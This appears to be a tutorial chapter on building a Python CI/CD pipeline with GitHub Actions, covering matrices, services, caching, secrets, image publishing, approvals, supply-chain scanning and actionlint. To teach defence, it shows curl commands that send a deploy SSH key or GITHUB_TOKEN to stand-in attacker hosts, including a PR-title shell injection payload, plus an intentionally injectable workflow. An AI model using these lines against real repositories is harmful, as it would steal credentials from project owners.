---
title: "GitHub Actions for Python: CI/CD Pipeline Explained"
description: "A CI/CD pipeline for Python with GitHub Actions: tests on several versions, a database in services, cache, secrets, Docker build and push, and approvals."
---

# GitHub Actions for Python: CI/CD Pipeline Explained

**In short.** CI is an automatic check of every change: a server takes a clean machine, installs the dependencies and runs the tests. CD is the automatic delivery of the checked version. In GitHub Actions a file in `.github/workflows/` describes it all: when to run, which steps to do and what is needed before deployment.

> **What you will take away from this chapter.** You will understand why every change should be checked on someone else's clean machine and not on your own laptop. First you will build "CI by hand": a plain Python script that runs a linter and tests in clean containers on several Python versions, and it finds a real error right away. Then you will see what such a script lacks, and how GitHub Actions describes the same thing: events, the job graph and job outputs, a matrix with `include`, `services`, cache and artifacts, secrets and permissions, publishing an image, environments with a human approval, a supply chain check and a check of the workflow itself before the push. Code: [`examples/docker_ci/ci/ci_by_hand.py`](https://github.com/NikoriakViktor/news_hub/blob/main/examples/docker_ci/ci/ci_by_hand.py), [`examples/docker_ci/workflows/`](https://github.com/NikoriakViktor/news_hub/tree/main/examples/docker_ci/workflows), [`.github/workflows/news_hub.yml`](https://github.com/NikoriakViktor/news_hub/blob/main/.github/workflows/news_hub.yml); versions: Docker 29.1, actionlint 1.7.12, uv 0.13, gitleaks 8.30.

## Story: "my tests are green" { #story }

News Hub already lives on a server ([uvicorn, nginx and HTTPS](production_server.md)). Taras helps Dmytro with tests: he adds a new dependency to them, runs `pytest` on his machine, sees green and merges the change into `main`. The next morning Dmytro updates the code on his laptop and cannot even install the dependencies. And in the evening Taras asks why the server still has the old version: one of the two was supposed to build a new image, but neither remembers who.

??? question "Think: Taras honestly ran the tests. What exactly did his "green" prove, and what did it not?"
    It proved only one thing: **on Taras's laptop**, with **his** Python version, **his** already installed packages and **his** files, the code passes the tests. It did not prove:

    - that the dependencies install at all on another Python version;
    - that he did not forget to commit a file that he has locally;
    - that **exactly this** checked code will reach the server and not something else.

    What is needed is a check that runs **on a clean machine**, **every time**, **the same for everyone**, and whose result is visible in the PR itself.

## First, plain Python: CI by hand { #plain-python }

Let's try it ourselves. The script [`ci_by_hand.py`](https://github.com/NikoriakViktor/news_hub/blob/main/examples/docker_ci/ci/ci_by_hand.py) does what Taras should have done: it runs the linter and then the tests of the example application on several Python versions, each in a **clean** `python:<version>-slim` container. Only the code gets there from the laptop, mounted read-only:

```python title="examples/docker_ci/ci/ci_by_hand.py (fragment)"
def in_clean_container(python: str, script: str) -> tuple[int, str, float]:
    cmd = [
        "docker", "run", "--rm",
        "-v", f"{ROOT}:/w:ro", "-w", "/w/app",
        ...
        f"python:{python}-slim", "sh", "-c", script,
    ]
    start = time.perf_counter()
    done = subprocess.run(cmd, check=False, capture_output=True, text=True)
    output = (done.stdout + done.stderr).strip().splitlines()
    return done.returncode, output[-1] if output else "", time.perf_counter() - start


def main() -> int:
    code, last, took = in_clean_container("3.13", "pip install -q ruff && ruff check --no-cache --extend-ignore EXE002 .")
    if code != 0:
        return 1                          # without lint we do not run the tests

    for python in PYTHONS:                # ["3.11", "3.13", "3.14"] or versions from the command line
        code, last, took = in_clean_container(
            python,
            "pip install -q -r requirements.txt -r requirements-dev.txt && pytest -q -p no:cacheprovider",
        )
        ...
```

The first run was on Python 3.10 (that is what the example's matrix said once) and 3.13:

```text
$ python ci/ci_by_hand.py 3.10 3.13
lint (ruff)          exit=0    3.8 с   All checks passed!
pytest · Python 3.10  exit=1    4.4 с   ERROR: No matching distribution found for httpx2>=2.16
pytest · Python 3.13  exit=0   14.3 с   3 passed in 0.33s
підсумок: впало на ['3.10']
```

The last line of this output means "summary: failed on 3.10".

??? question "Think: the tests passed on 3.13. What happened on 3.10, and why did Taras not see it?"
    On 3.10 the tests did not even start: `pip` did not find the package `httpx2>=2.16`. This package has `requires_python = ">=3.11"`, so there are simply no versions of it for Python 3.10. Taras works on a newer Python, and everything installed for him. This is exactly how "it works on my machine" breaks: not the code but the **environment**.

    The script really did find this error: the matrix of the example [`workflows/ci.yml`](https://github.com/NikoriakViktor/news_hub/blob/main/examples/docker_ci/workflows/ci.yml) contained `3.10`, although the test dependencies no longer supported it. After this run the lowest version in the matrix became 3.11.

With the right set of versions:

```text
$ time python ci/ci_by_hand.py
lint (ruff)          exit=0    3.2 с   All checks passed!
pytest · Python 3.11  exit=0   14.3 с   3 passed in 0.34s
pytest · Python 3.13  exit=0   13.9 с   3 passed in 0.33s
pytest · Python 3.14  exit=0   15.5 с   3 passed in 0.33s
підсумок: усе зелене

real	0m49.647s
```

The summary line here means "everything is green".

One small thing is also real: without `--extend-ignore EXE002`, ruff in the container complained `The file is executable but no shebang is present`. The code lies on a Windows disk (`/mnt/c` in WSL), where all files look executable, while in git and on GitHub they do not. Even a "clean container" on your laptop is not completely clean.

??? question "Think: the script works and finds errors. Why do teams still not make do with it?"
    - **You have to remember to run it.** Taras would have forgotten this time too. A check that a person has to start is not a check.
    - **Only the one who ran it sees the result.** The PR does not show that the tests passed, and nothing can forbid the merge if they did not.
    - **Slow and sequential.** 50 seconds on a laptop, one version after another. And real tests also need Redis and PostgreSQL.
    - **No delivery.** The script builds nothing and publishes nowhere; somebody has to build the image for the server by hand again.
    - **No secrets and no permissions.** To publish an image or deploy, the script will need keys, and they will lie on somebody's laptop.
    - **A laptop is not a clean machine**, as `EXE002` showed.

    All of this is covered by a service that runs such checks by itself, on every change, on clean machines, and shows the result in the PR. For GitHub that is **GitHub Actions**.

## Idea: control on the assembly line { #idea }

Imagine a factory. A worker has assembled a part and says: "It is fine, I checked." If the factory takes everyone's word for it, sooner or later a faulty part reaches a customer. That is why there is an **inspection station** on the line: every part goes through the same measurements with the same tool, and without the "checked" stamp it does not move on. A worker cannot "forget" to pass inspection: the line carries the part there by itself.

- **CI** (continuous integration) is the inspection station: every change (push, PR) automatically goes through the linter, the tests and a build on a clean machine.
- **CD** (continuous delivery/deployment) is packing and delivery: an artifact (for us, an image) is built from the checked commit, gets an immutable "barcode" (a `sha256:…` digest) and is delivered to the server. **Exactly the box** that was checked is delivered.

In GitHub Actions these notions have specific names:

- A **workflow** is a YAML file in `.github/workflows/`: the whole line.
- An **event** (`on:`) is what starts the line: a push, a PR, a tag, a schedule, a button.
- A **job** is one station of the line: a separate **clean** virtual machine (runner). Jobs run in parallel unless told otherwise.
- A **step** is a step inside a job: a `run:` command or a ready `uses:` action.
- An **action** is a ready step written by someone: `actions/checkout`, `actions/setup-python`, `docker/build-push-action`.

## Problem { #problem }

"It works on my computer" does not mean it works on a clean machine, on another Python version, with PostgreSQL instead of SQLite. And it certainly does not mean that exactly the checked code will reach the server. CI runs checks on every change. CD makes an artifact, such as an image, from the checked commit and delivers it.

[Step 12](../tutorials/12_ci_cd/index.md) builds the CI/CD of News Hub: triggers and `paths`, `concurrency`, two Python versions, minimum dependency versions, PostgreSQL in `services`, `mypy`, a smoke test of the stack, `GITHUB_TOKEN` permissions, publishing to `ghcr.io`. This page describes GitHub Actions in general: the job graph and job outputs, a matrix with `include`, cache and artifacts, environments with a human approval, and checking a workflow before the push.

## Mental model { #mental-model }

```mermaid
flowchart TD
    classDef step     fill:#eceff1,stroke:#546e7a,stroke-width:1px,color:#1a1a1a;
    classDef decision fill:#e3f2fd,stroke:#1565c0,stroke-width:2px,color:#1a1a1a;
    classDef success  fill:#e8f5e9,stroke:#2e7d32,stroke-width:2px,color:#1a1a1a;
    classDef error    fill:#ffebee,stroke:#c62828,stroke-width:3px,color:#1a1a1a;
    classDef warning  fill:#fff8e1,stroke:#e65100,stroke-width:2px,color:#1a1a1a;

    E["event: pull_request,<br>push, tag, manual"]
    L["lint"]
    T["test × matrix<br>services: Redis"]
    A["artifact:<br>JUnit report"]
    I["image: build;<br>push, not for PRs"]
    G{"environment<br>production"}
    H["human: Approve"]
    D["deploy by digest"]
    E --> L --> T --> I
    T -.-> A
    I -->|"outputs.digest"| G
    G --> H --> D

    class E,L,T,I step
    class A step
    class G decision
    class H warning
    class D success
```

A **workflow** is a graph of **jobs**. Each job is a separate clean machine, so data between jobs is passed explicitly: through `outputs` (short strings) or artifacts (files). `needs` sets the order, `if` decides whether to run a job. An **environment** is a gate before deployment: its own secrets, rules and, if needed, a human approval.

Compare with our script: `lint` → tests on several versions is the same as `ci_by_hand.py`. What is new: `services` (Redis next to the tests), building the image, deployment and a person who approves it.

The example of this page is [`examples/docker_ci/workflows/ci.yml`](https://github.com/NikoriakViktor/news_hub/blob/main/examples/docker_ci/workflows/ci.yml): lint → tests in a matrix with Redis → image → deploy to staging and production.

!!! warning "What was checked"
    The example **has not been run on GitHub**: it lies outside `.github/workflows/`, and GitHub does not see it. The file
    was checked with `actionlint` 1.7.12 together with shellcheck (0 errors). The same lint and pytest steps for the
    matrix versions (3.11, 3.13, 3.14) were run locally in clean containers (`ci_by_hand.py` above), without Redis.
    How this works on a real run can be seen in the News Hub workflow ([step 12](../tutorials/12_ci_cd/order_and_parallel.md#waves)).

## Events { #triggers }

The first thing the script lacked: you had to remember to run it. In a workflow `on:` solves this: a list of events on which GitHub starts the line by itself.

```yaml title="ci.yml (fragment)"
on:
  push:
    branches: [main]
    tags: ["v*"]                       # release: git tag v1.2.0 && git push --tags
  pull_request:                        # a PR into any branch
  workflow_dispatch:                   # the "Run workflow" button in the Actions tab
    inputs:
      deploy: { description: "Після збірки задеплоїти на staging", type: boolean, default: false }
```

The description string in this file, `Після збірки задеплоїти на staging`, means "Deploy to staging after the build".

??? question "Think: a stranger opened a PR to your repository from their fork. The workflow runs their code. What must this code not get?"
    Secrets and write permission. Otherwise anyone could open a PR in which a test does `curl https://attacker/?key=$DEPLOY_SSH_KEY` and get the key to your server. That is why, for a `pull_request` from a fork, GitHub issues a read-only token and passes no secrets. But there is a trigger that bypasses this protection, and you have to be careful with it.

- **`pull_request`** runs the code from the PR with **limited permissions**: for a PR from a fork `GITHUB_TOKEN` can only read, and there are no secrets. This is the right trigger for checks.
- **`pull_request_target`** runs the workflow from the branch the PR is merged **into**, with full permissions and secrets. If it does a `checkout` of the PR's code and runs it, the stranger's code gets your secrets. It is used only for actions that involve no foreign code: labels, comments.
- **`schedule`** (`cron: "0 3 * * 1"`) is for nightly checks with new dependency versions. The time is in UTC, and a run may start late.
- `branches`, `paths` and `concurrency` for PRs are covered in [step 12: when CI runs](../tutorials/12_ci_cd/triggers.md#pull-request).

## Jobs: `needs`, `if`, `outputs` { #jobs }

In the script everything went one after another, because the loop said so. In a workflow jobs run **in parallel** by default, each on its own machine. `needs` sets the order: "this job waits for that one".

```yaml title="ci.yml (fragment)"
  image:
    needs: test
    outputs:
      digest: ${{ steps.build.outputs.digest }}       # the step with id: build
  deploy-production:
    needs: image                                      # not deploy-staging, see below
    if: startsWith(github.ref, 'refs/tags/v')
    steps:
      - env:
          IMAGE: ghcr.io/${{ github.repository }}/example-app@${{ needs.image.outputs.digest }}
```

??? question "Think: the `image` job built an image on one machine, and `deploy-production` works on another, clean one. How will the deployment learn **which** image to deploy?"
    By itself it will not: the machines share no disk. The first job has to **give out** the value explicitly, and the second has to **take** it explicitly. For a short string (the image digest) these are `outputs`; for files, artifacts ([below](#artifacts)).

- **`outputs`** are strings that a job hands to the following ones through `needs.<job>.outputs.<name>`. Here it is the image digest (`sha256:…`): the deployment takes **the same** image that was built and checked, not "the latest by tag".
- **A skipped `needs` also skips the dependent job.** On a `v*` tag the `deploy-staging` job is skipped (its `if` requires `main`). If production depended on staging, it would be skipped too, and a release would never be deployed. That is why production depends on `image`. The rule can be bypassed with `if: always() && needs.x.result != 'failure'`, but it is easy to get that wrong.
- **Status functions.** Without them `if` implicitly contains `success()`. `if: always()` runs a step even after a failure (reports, cleanup), `if: failure()` only after a failure (notifications), `if: cancelled()` after a cancellation.
- Waves of parallel jobs, the price of parallelism and `timeout-minutes`: [step 12: order and parallelism](../tutorials/12_ci_cd/order_and_parallel.md#needs).

## The matrix { #matrix }

In the script the Python versions are listed in `PYTHONS` and walked through in a loop, one after another. In a workflow the same list is a **matrix**: GitHub creates separate jobs from it and runs them in parallel.

```yaml title="ci.yml (fragment)"
    continue-on-error: ${{ matrix.experimental }}
    strategy:
      fail-fast: false
      matrix:
        python: ["3.11", "3.13"]          # 3.11 is the lowest: httpx2 from requirements-dev.txt requires >=3.11
        experimental: [false]
        include:
          - python: "3.14"
            experimental: true
```

??? question "Think: how many jobs will this matrix create? Two values of `python`, one of `experimental` and one more entry in `include`."
    A matrix is a Cartesian product: `python × experimental` = 2 × 1 = 2 jobs. Then, for each entry, `include` looks for a combination that can be extended **without changing** its existing values. `python: "3.14"` would change a value, so it becomes a **new** combination. That makes 3 jobs in total:

| job | `matrix.python` | `matrix.experimental` | does a failure block the PR? |
|---|---|---|---|
| pytest · Python 3.11 | 3.11 | false | yes |
| pytest · Python 3.13 | 3.13 | false | yes |
| pytest · Python 3.14 | 3.14 | true | no (`continue-on-error`) |

- **The lowest version is the most important.** It is what catches the error from the story: a dependency that no longer supports an old Python. The highest catches deprecated APIs that have been removed.
- **`exclude`** removes combinations from the product, for example `{os: windows-latest, python: "3.10"}`.
- **`fail-fast: false`**: one version fails, the others run to the end. This shows whether the problem is in one version or in all. The default is `true`: the first failure cancels the others.
- **Python versions as strings.** YAML reads `3.10` without quotes as the number `3.1`.
- **`max-parallel`** limits how many combinations run at once, if, for example, they share an external resource.
- Why News Hub has exactly these two versions and what else checking the minimum dependency versions gives: [step 12: what exactly to check](../tutorials/12_ci_cd/what_to_check.md#matrix).

## `services` { #services }

Our script ran the tests without Redis: the `/visits` test checked only the "Redis is not set" branch. To check the real counter, you need Redis next to the tests, as in Compose. In a workflow that is `services`:

```yaml title="ci.yml (fragment)"
    services:
      redis:
        image: redis:7-alpine
        ports: ["6379:6379"]
        options: >-
          --health-cmd "redis-cli ping"
          --health-interval 5s
    env:
      REDIS_URL: redis://localhost:6379/0
```

??? question "Think: in Compose the API found Redis at `redis:6379`. Why is it `localhost:6379` here?"
    Because here the tests run **not in a container** but directly on the runner machine. The Redis container publishes a port to this machine (`ports`), and from there it is reachable as `localhost`. If the job itself ran in a container (`container:`), both would be in one Docker network, and the address would be the service name, `redis:6379`, as in [Compose](compose.md#networks).

- The container starts before the first step, and the runner **waits for the healthcheck** from `options`. Without it the tests may start before Redis.
- `services` work only on Linux runners.
- PostgreSQL in `services`, `alembic check`, and why SQLite in tests does not replace it: [step 12](../tutorials/12_ci_cd/what_to_check.md#postgres).

## Cache { #cache }

In the script every Python version installed the packages from scratch each time, hence 14 seconds for each. On GitHub the machine is also clean every time. A cache keeps between runs what is slow to download and easy to restore: pip packages, Docker layers. It is found by a **key**.

```yaml title="ci.yml (fragment)"
      - uses: actions/setup-python@v6
        with:
          python-version: ${{ matrix.python }}
          cache: pip
          cache-dependency-path: ${{ env.APP_DIR }}/requirements*.txt   # the key is a hash of these files
```

```yaml title=".github/workflows/docs.yml (fragment)"
      - run: echo "cache_id=$(date --utc '+%V')" >> $GITHUB_ENV      # week number
      - uses: actions/cache@v4
        with:
          key: mkdocs-material-${{ env.cache_id }}
          path: ~/.cache
          restore-keys: |
            mkdocs-material-
```

??? question "Think: what happens if the cache key is just `pip`, without a hash of the files?"
    The cache is saved once and is never updated again: the key is the same, so GitHub considers the cache current. You added a dependency to `requirements.txt`, and pip downloads it again every time, while the cache stays old. That is why the key is built from what the cache contents depend on.

- **The key must change together with what you cache.** The hash of `requirements*.txt` changed, so the pip cache is built again. In `docs.yml` the key is the week number: the cache is refreshed once a week.
- **`restore-keys`** is a fallback prefix. There is no exact key, so the freshest cache with the prefix `mkdocs-material-` is taken, and at the end of the job a new one is saved.
- **The Docker layer cache**: `cache-from: type=gha` and `cache-to: type=gha,mode=max` in `docker/build-push-action` keep layers in the Actions cache. Without them every run installs the dependencies from scratch, because the machine is clean every time.
- **A cache is not for results.** It can be evicted (there is a size limit per repository), and a job must not depend on it. Results that are needed later are passed as artifacts.

## Artifacts { #artifacts }

The script printed only the last line of the output. When a test fails, you want to see the full report, and not in somebody else's console but on the run's page. For files that a job has created and wants to hand to a person or to a following job there are **artifacts**:

```yaml title="ci.yml (fragment)"
      - run: pytest -q --junitxml=junit-${{ matrix.python }}.xml
      - uses: actions/upload-artifact@v4
        if: always()                     # the report is needed exactly when the tests failed
        with:
          name: junit-${{ matrix.python }}
          path: ${{ env.APP_DIR }}/junit-*.xml
          retention-days: 7
```

| | Cache | Artifact |
|---|---|---|
| what for | to speed up later runs | a result of this run: a report, coverage, a build |
| who sees it | later runs | a person on the run's page, following jobs (`download-artifact`) |
| guarantee | may be evicted | kept for `retention-days` |

- **`if: always()`.** Without it the step after a failed `pytest` is skipped, and the report disappears exactly when it is needed.
- **`path` is relative to the root of the workspace**; `defaults.run.working-directory` does not apply to `uses:`. Hence the path `${{ env.APP_DIR }}/junit-*.xml`.
- **The name is unique within a run.** In a matrix it is built from `matrix.*`, otherwise the second job fails with a name conflict.
- Coverage as an artifact is an exercise in [step 12](../tutorials/12_ci_cd/checkpoint.md#coverage-artifact).

## Secrets, variables, permissions { #secrets }

To publish an image and deploy, a workflow needs keys. A script on a laptop would have to keep them in a file. GitHub stores them apart from the code and shows them as `***` in the log:

| What | Where it is set | In the workflow |
|---|---|---|
| a repository secret | Settings → Secrets and variables → Actions | `${{ secrets.DEPLOY_SSH_KEY }}`; in the log, `***` |
| an environment secret | Settings → Environments → `production` → secrets | only in jobs with `environment: production` |
| a variable (not a secret) | Settings → Secrets and variables → **Variables** | `${{ vars.DEPLOY_HOST }}` |
| a temporary token | issued to every run | `${{ secrets.GITHUB_TOKEN }}`, permissions come from the `permissions` block |

`permissions: contents: read` for the whole workflow and separate permissions for a particular job: [step 12: permissions](../tutorials/12_ci_cd/permissions_and_publish.md#permissions).

??? question "Think: a `run:` step prints the PR title through the expression `${{ github.event.pull_request.title }}`. What happens if an attacker made up the title?"
    Say the step is this:

    ```yaml
    - run: echo "${{ github.event.pull_request.title }}"
    ```

    and the PR title is `"; curl https://evil.example/?t=$GITHUB_TOKEN #`. GitHub substitutes the `${{ … }}` expression into the **text of the script** before the shell starts. The script becomes this:

    ```bash
    echo ""; curl https://evil.example/?t=$GITHUB_TOKEN #"
    ```

    The PR title has turned into a command. This is an injection, like SQL injection, only in the shell.

Hence three rules:

- **Event data only through `env`, never straight into `run:`.** With `env: TITLE: ${{ … }}` and `"$TITLE"` the value stays data: the shell receives it as a variable, not as a part of the code. `IMAGE`, `SSH_KEY` and `HOST` are passed the same way in the example's deployment.
- **Third-party actions are pinned to a commit SHA**: `uses: owner/action@<40 characters of the SHA>`. The owner can move the `v3` tag to different code. For `actions/*` and `docker/*` a major version tag is enough; for unknown authors you need the SHA.
- **OIDC instead of long-lived cloud keys.** `permissions: id-token: write` lets a job get a short-lived token that AWS, GCP or Azure exchange for access. Then there is no key in the secrets at all.

## Publishing the image { #image }

Now CD, which the script did not do at all. The checked code has to become an image in a registry, from which the server will take it.

```yaml title="ci.yml (fragment)"
      - id: meta
        uses: docker/metadata-action@v5
        with:
          images: ghcr.io/${{ github.repository }}/example-app
          tags: |
            type=ref,event=pr                  # pr-42
            type=semver,pattern={{version}}    # 1.2.0 from the tag v1.2.0
            type=sha                           # sha-1a2b3c4
      - id: build
        uses: docker/build-push-action@v6
        with:
          push: ${{ github.event_name != 'pull_request' }}
```

??? question "Think: the server is deployed with the `latest` tag. Between the build and the deployment someone merged another PR. Which image will the server get?"
    The newer one, built from the second PR, although it was the first one that was checked and approved. A tag is a **sticker** that can be moved to a different box. A digest (`sha256:…`) is a **barcode** computed from the very contents of the image: different contents, different digest. That is why the deployment takes the digest from `outputs`.

- **A PR only builds the image.** This shows that the `Dockerfile` is not broken, while the registry is not cluttered with images from every PR. A push from a fork PR would not get through anyway: the token is read-only.
- **Tags for people, digests for machines.** `1.2.0` and `sha-…` are convenient for reading and rolling back. The deployment takes `@sha256:…` from `outputs`: a tag can be overwritten, a digest cannot.
- **Scanning** (Trivy, Docker Scout) is put as a step between the build and the push, or as a separate job over the published digest ([scanning the image](docker_image.md#scan)).
- Logging in to `ghcr.io` with `GITHUB_TOKEN`, a lowercase package name, the way from push to registry: [step 12: publishing](../tutorials/12_ci_cd/permissions_and_publish.md#publish).

## Environments: a gate before deployment { #environments }

The last station of the line is deployment. Here the automation stops in front of a door, and a person opens it.

```yaml title="ci.yml (fragment)"
  deploy-production:
    environment:
      name: production
      url: https://example.com
    concurrency:
      group: deploy-production
      cancel-in-progress: false
```

An environment is created in Settings → Environments, and it adds to a job:

- **Protection rules**: required reviewers (the job waits until a person presses "Approve"), a delay before the start, allowed branches and tags. A deployment to production from an arbitrary branch is impossible, even if somebody changed the workflow.
- **Its own secrets.** The production SSH key is visible only to jobs with `environment: production`, and only after approval.
- **A history of deployments** with a `url` link on the repository page.

??? question "Think: for PR checks `cancel-in-progress: true`, and for deployment `false`. Why not the same?"
    A PR check made outdated by a new push is of no use to anyone: its result is about old code. Cancelling it saves minutes. But a deployment cut off in the middle leaves the server in an unknown state: half of the containers are new, half old, a migration started and did not finish. So the next deployment **waits** for the previous one and does not cut it off.

Whether to deploy automatically or by hand, and what CI must check for that: [step 12: deploy automatically?](../tutorials/12_ci_cd/permissions_and_publish.md#auto-deploy).

## The supply chain: lock, vulnerabilities, secrets { #supply-chain }

Tests check **your** code. But 68 more packages written by others get into the image, and everything that was ever committed gets into the git history.

??? question "Think: which of these will none of your tests find?"
    - Someone added a package to `requirements.txt` but forgot to regenerate the lock: an old version went into the image.
    - A vulnerability was found yesterday in a package you did not change.
    - Someone committed an API key and removed it in the next commit. It is not in the current files, but it is in the git history, and everyone who cloned the repository can see it.

    Tests are powerless here: the code works. You need a separate job that checks exactly the **dependencies and the history**.

An example is the `supply-chain` job in [`news_hub.yml`](https://github.com/NikoriakViktor/news_hub/blob/main/.github/workflows/news_hub.yml) (step 12):

```yaml title=".github/workflows/news_hub.yml (fragment)"
  supply-chain:
    name: залежності й секрети
    steps:
      - uses: actions/checkout@v5
        with:
          fetch-depth: 0             # the whole history: a secret removed by the next commit stays in git
      - uses: astral-sh/setup-uv@v6
      - name: requirements.lock відповідає requirements.txt
        # uv takes versions from the existing lock: the file changes only when requirements.txt changes
        run: |
          uv pip compile requirements.txt --universal --python-version 3.11 --generate-hashes -o requirements.lock
          git diff --exit-code -- requirements.lock
      - name: відомі вразливості в залежностях образу (pip-audit, база PyPA)
        run: uvx pip-audit==2.10.1 -r requirements.lock --require-hashes --disable-pip --progress-spinner off
      - name: секрети в історії git (gitleaks; навчальні значення — .gitleaks.toml)
        working-directory: .
        run: >-
          docker run --rm --user "$(id -u):$(id -g)" -v "$PWD:/repo:ro"
          ghcr.io/gitleaks/gitleaks:v8.30.1 git /repo --config /repo/.gitleaks.toml --redact --no-banner
          --log-opts="--exclude=refs/remotes/origin/gh-pages --all"
  ...
  publish:
    needs: [tests, min-versions, postgres, types, supply-chain, docker]
```

The names in this file mean: "dependencies and secrets", "requirements.lock matches requirements.txt", "known vulnerabilities in the image dependencies (pip-audit, PyPA database)" and "secrets in the git history (gitleaks; training values are in .gitleaks.toml)".

**1. The lock is in sync with `requirements.txt`.** The image installs its dependencies from `requirements.lock` with `--require-hashes` ([the image](docker_image.md#news-hub)). If someone added a dependency to `requirements.txt` and forgot to regenerate the lock, everything looks normal in CI, but old packages go to the server. The check uses a property of `uv pip compile`: if the `-o` file already exists, uv **prefers the versions written in it**, as long as they satisfy the requirements. So generating it again does not "pull in" new releases but reproduces the same file. `git diff --exit-code` fails only when the lock has really drifted from `requirements.txt`. In a copy of step 12 (uv 0.13.5):

```text
$ uv pip compile requirements.txt --universal --python-version 3.11 --generate-hashes -o requirements.lock   # без змін
lock in sync                                                       ← файл байт у байт той самий

$ echo 'tenacity>=8' >> requirements.txt && uv pip compile … -o requirements.lock
2028c2028,2030
<     # via google-genai
---
>     # via
>     #   -r requirements.txt
>     #   google-genai
exit=1                                                             ← tenacity уже був транзитивно, але lock змінився
```

The notes in this output say: "no changes", "the file is the same byte for byte" and "tenacity was already there transitively, but the lock changed".

Without an existing `-o` file, uv would choose the newest versions, and the check would fail with every new release on PyPI. To update dependencies deliberately, you run `uv pip compile … --upgrade` (or `--upgrade-package <name>`) and commit the new lock.

**2. Known vulnerabilities.** `pip-audit` checks the exact versions from the lock against a database of vulnerabilities in Python packages. `--require-hashes` and `--disable-pip` mean that it takes the versions from the file itself, without resolving anything again:

```text
$ uvx pip-audit==2.10.1 -r requirements.lock --require-hashes --disable-pip --progress-spinner off
No known vulnerabilities found
```

This is the result on the day of the run. Tomorrow a CVE may appear for the same versions, and the job will fail without any change in the code. That is how it should be: the package has to be updated. `pip-audit` does not see the Debian packages from the base image. They need an image scanner ([scanning](docker_image.md#scan)).

**3. Secrets in the history.** `gitleaks git` checks **all commits**, not only the current files. Hence `fetch-depth: 0`: by default `actions/checkout` takes only the last commit, and the scanner would not see the history. `--redact` does not print a found value into the CI log, and `:ro` mounts the repository read-only. To repeat it locally (from the repository root): `--log-opts` takes all branches except `gh-pages`, which holds only the built book, generated anew from `main` every time; the history of that branch is hundreds of megabytes of full copies of the site, and a scan including it does not fit into `timeout-minutes`.

```text
$ docker run --rm -v "$PWD:/repo:ro" ghcr.io/gitleaks/gitleaks:v8.30.1 git /repo --config /repo/.gitleaks.toml --redact --no-banner \
    --log-opts="--exclude=refs/remotes/origin/gh-pages --all"
INF 93 commits scanned.
INF scanned ~20743357 bytes (20.74 MB) in 3.3s
INF no leaks found
```

[`.gitleaks.toml`](https://github.com/NikoriakViktor/news_hub/blob/main/.gitleaks.toml) turns on the standard rules (`useDefault = true`) and allows only four **exact** training values: a JWT with `alg: none` from the tests, a demo token, the one-off `JWT_SECRET` of the check stack, an obviously fake secret of an example. The permission is by exact string and not by the `tests/` or `docs/` folder: a real secret put there will still be found. If the scanner found a real secret, deleting it from the history is not enough. The secret is changed and considered compromised.

**4. Publishing waits.** `supply-chain` is in the `needs` of the `publish` job. An image with an out-of-sync lock, with a known vulnerability, or after a commit with a secret will not get into `ghcr.io`.

## Checking before the push: `actionlint` { #actionlint }

A mistake in a workflow is usually visible only after the push: the run does not start, or fails a minute later. And some mistakes GitHub will not show at all.

??? question "Think: the file [`workflows/broken.yml`](https://github.com/NikoriakViktor/news_hub/blob/main/examples/docker_ci/workflows/broken.yml) has four mistakes. Find them before you look at the output."

    ```yaml title="examples/docker_ci/workflows/broken.yml (without the two comment lines at the start)"
    name: broken
    on: [pull_request]
    permissions:
      contents: read
      package: write
    jobs:
      test:
        runs-on: ubuntu-latest
        strategy:
          matrix:
            python: ["3.10", "3.13"]
        steps:
          - uses: actions/setup-python@v6
            with:
              python-version: ${{ matrix.pyhton }}
          - run: echo "title=${{ github.event.pull_request.title }}"
      deploy:
        needs: tests
        runs-on: ubuntu-latest
        steps:
          - run: echo ok
    ```

    `package` instead of `packages`, `pyhton` instead of `python`, the PR title straight in `run:`, `needs: tests` instead of `test`. Now let's check with a tool.

[`actionlint`](https://github.com/rhysd/actionlint) checks a file locally: syntax, job names in `needs`, expression contexts, permissions, and, with shellcheck, the scripts in `run:` too.

```text
$ actionlint workflows/ci.yml
$ echo $?
0

$ actionlint workflows/broken.yml
workflows/broken.yml:7:3: unknown permission scope "package". all available permission scopes are "actions", …, "packages", … [permissions]
workflows/broken.yml:17:31: property "pyhton" is not defined in object type {python: number} [expression]
workflows/broken.yml:18:30: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. … [expression]
workflows/broken.yml:19:3: job "deploy" needs job "tests" which does not exist in this workflow [job-needs]
```

GitHub will reject only two of the four: the unknown permission and the `needs` pointing at a job that does not exist (the workflow will not start). The other two pass silently. `matrix.pyhton` becomes an empty string, and both jobs run on the default Python version. The PR title gets into the script as code.

To install: `pip install actionlint-py` (a ready binary), or download it from the releases. `python -c "import yaml; yaml.safe_load(open('ci.yml'))"` also checks the YAML syntax without the Actions rules, but it does not see mistakes of meaning.

!!! tip "Interactive diagram"
    [CI/CD: from a PR to an image in ghcr.io](../interactive/ci_cd_flow.html){ target=_blank }

## In News Hub { #news-hub }

| Mechanism | In the repository's workflows | Where it is explained |
|---|---|---|
| events, `paths`, `concurrency` | `news_hub.yml`, `steps.yml`: PR without `branches`, `paths` including the workflow itself | [step 12: triggers](../tutorials/12_ci_cd/triggers.md) |
| `needs`, `if` | `docker` after `tests`; `publish` after all of them and only on a push to `main` | [step 12: order](../tutorials/12_ci_cd/order_and_parallel.md) |
| matrix | `python: ["3.11", "3.13"]`, `fail-fast: false`; in `steps.yml`, 13 folders | [step 12: what to check](../tutorials/12_ci_cd/what_to_check.md#matrix) |
| `services` | PostgreSQL 16 and Redis 7 with a healthcheck | [step 12](../tutorials/12_ci_cd/what_to_check.md#postgres) |
| cache | `setup-python` with `cache: pip`; in `docs.yml`, `actions/cache` with a weekly key | — |
| permissions | `contents: read`; `packages: write` only in `publish`; `docs.yml` has `contents: write` for `gh-pages` | [step 12: permissions](../tutorials/12_ci_cd/permissions_and_publish.md#permissions) |
| secrets | there are no real ones; the smoke password is generated and masked (`::add-mask::`); gitleaks scans the whole history | [step 12: secrets](../tutorials/12_ci_cd/permissions_and_publish.md#secrets) |
| image | `metadata-action` (`type=sha`, `latest`) + `build-push-action` to `ghcr.io`; `publish` waits for `supply-chain` too | [step 12: publishing](../tutorials/12_ci_cd/permissions_and_publish.md#publish) |
| supply chain | the `supply-chain` job: the lock is in sync with `requirements.txt`, `pip-audit` over the lock, gitleaks with `fetch-depth: 0`; `paths` include `.gitleaks.toml` too | [above](#supply-chain) |

What News Hub does not have: artifacts (only an exercise), a Docker layer cache (`cache-from`), environments and automatic deployment. Deployment is manual, as in step 11.

## Common mistakes { #mistakes }

| Mistake | Consequence | The right way |
|---|---|---|
